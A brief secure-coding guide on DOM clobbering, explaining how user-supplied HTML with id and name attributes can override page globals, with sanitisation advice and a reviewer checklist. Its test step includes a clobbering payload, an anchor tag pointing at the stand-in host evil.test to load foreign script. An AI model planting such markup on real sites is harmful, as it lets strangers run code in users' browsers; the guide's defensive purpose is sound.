# User HTML that takes a variable's place
dom-clobbering | CWE-79 | OWASP DOM Clobbering Prevention, read 2026-12-23
How they get in: script-free HTML with their `id` or `name` becomes `window.config`, and your script trusts it.
Build so: on pages with user HTML, do not read settings from `window` or `document` names. Remove or prefix `id` and `name` in that HTML (DOMPurify `SANITIZE_NAMED_PROPS`).
Attack test: post `<a id="config" name="url" href="//evil.test/a.js">`, twice: the script keeps its own value and loads nothing foreign. A user's heading `id="intro"`, kept as `user-content-intro`, passes.
Reviewer asks: is every global or document name the script reads safe from user HTML?
In plain words: a comment with no script in it could still make your page run a stranger's code.
